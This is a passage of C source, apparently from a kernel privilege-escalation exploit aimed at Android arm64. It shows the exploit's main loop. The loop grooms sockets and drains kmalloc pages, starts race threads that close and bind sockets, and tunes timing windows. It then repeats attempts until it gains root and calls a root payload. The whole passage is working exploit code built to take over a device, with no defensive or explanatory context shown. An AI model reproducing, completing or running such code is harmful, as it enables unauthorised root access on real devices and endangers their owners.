				    "(the kernel refused every size; the RX "
				    "window cannot open)\n", e);
			close(pf);
			g_filt = want > 63 ? want : 0;
		} else if (pf >= 0) {
			close(pf);
		}
	}

	txfd = make_tx_socket();
	if (txfd < 0) {
		LOG("[-] tx socket errno=%d\n", errno);
		return 1;
	}

	/* -p: report the deterministic failures that otherwise cost a full
	 * watch window before the user sees anything.  The KASLR leak is
	 * left out on purpose: it is flaky on a cold boot and the app warms
	 * tracefs before the real run. */
	if (g_probe_only) {
		int pv = -1;

		if (g_filt == 0) {
			LOG("[-] preflight: hold filter unusable\n");
			return 1;
		}
		if (groom_victim(&pv) != 0) {
			LOG("[-] preflight: groom of %d sockets failed "
			    "errno=%d (raise RLIMIT_NOFILE or lower -n)\n",
			    g_groom_n, errno);
			return 1;
		}
		close(pv);
		LOG("[+] preflight ok build=%s filt=%d groom=%d burst=%d "
		    "ctl_len=%zu\n", build[0] ? build : "(unknown)", g_filt,
		    g_groom_n, g_burst, g_ctl_len);
		return 0;
	}

	/* pin order-3 kmalloc pages first */
	for (dr = 0; dr < CTL_DRAIN; dr++) {
		pthread_t t;
		struct drain_arg *a;
		int s, r;

		if (make_ctl_pair(&s, &r) != 0)
			break;
		prime_ctl_pair(s);
		a = malloc(sizeof(*a));
		if (!a)
			break;
		a->fd = s;
		a->cpu = CLOSER_CPU0 + (dr & 1);
		pthread_create(&t, NULL, drain_worker, a);
		pthread_detach(t);
	}
	LOG("[*] drains=%d\n", dr);

	/* all threads before any victim exists */
	{
		int w;

		for (w = 0; w < NCLOSER; w++) {
			pthread_t t;

			pthread_create(&t, NULL, closer_worker,
				       (void *)(intptr_t)w);
			pthread_detach(t);
		}
		while (g_cw_ready < NCLOSER)
			sched_yield();
		LOG("[*] closers=%d\n", g_cw_ready);
	}
	{
		pthread_t t;

		pthread_create(&t, NULL, binder_worker, NULL);
		pthread_detach(t);
	}
	LOG("[*] binder up\n");

	if (g_bind_auto)
		calibrate_bind_window();

	LOG("[*] start attempts=%d groom=%d filt=%d burst=%d "
	    "close=%llu+%llu*%llu bind=%llu+%llu*%llu sweep=%s\n",
	    g_attempts, g_groom_n, g_filt, g_burst,
	    (unsigned long long)g_close_base_ns,
	    (unsigned long long)g_close_step_ns,
	    (unsigned long long)g_close_period,
	    (unsigned long long)g_bind_base_ns,
	    (unsigned long long)g_bind_step_ns,
	    (unsigned long long)g_bind_period,
	    g_close_auto ? "auto" : "pinned");

	g_loop_t0_ms = mono_ms();
	for (i = 0; i < g_attempts; i++) {
		if (geteuid() == 0) {
			g_win = 1;
			LOG("[+] root before attempt %d\n", i);
			break;
		}
		if (do_attempt(i, txfd) == 1)
			break;
	}
	if (g_win || geteuid() == 0)
		root_payload();
	LOG("[-] done attempts=%d uid=%d euid=%d\n", i, getuid(), geteuid());
	return 2;
}

/* Bionic requires PT_TLS p_align >= 64 on arm64. lld emits 8 when nothing in
 * the link asks for more, and the binary is then rejected at load:
 *   "executable's TLS segment is underaligned: alignment is 8 ... needs 64".
 * A 64-byte aligned thread-local forces the segment alignment. */
__thread char g_tls_align[64] __attribute__((used, aligned(64)));
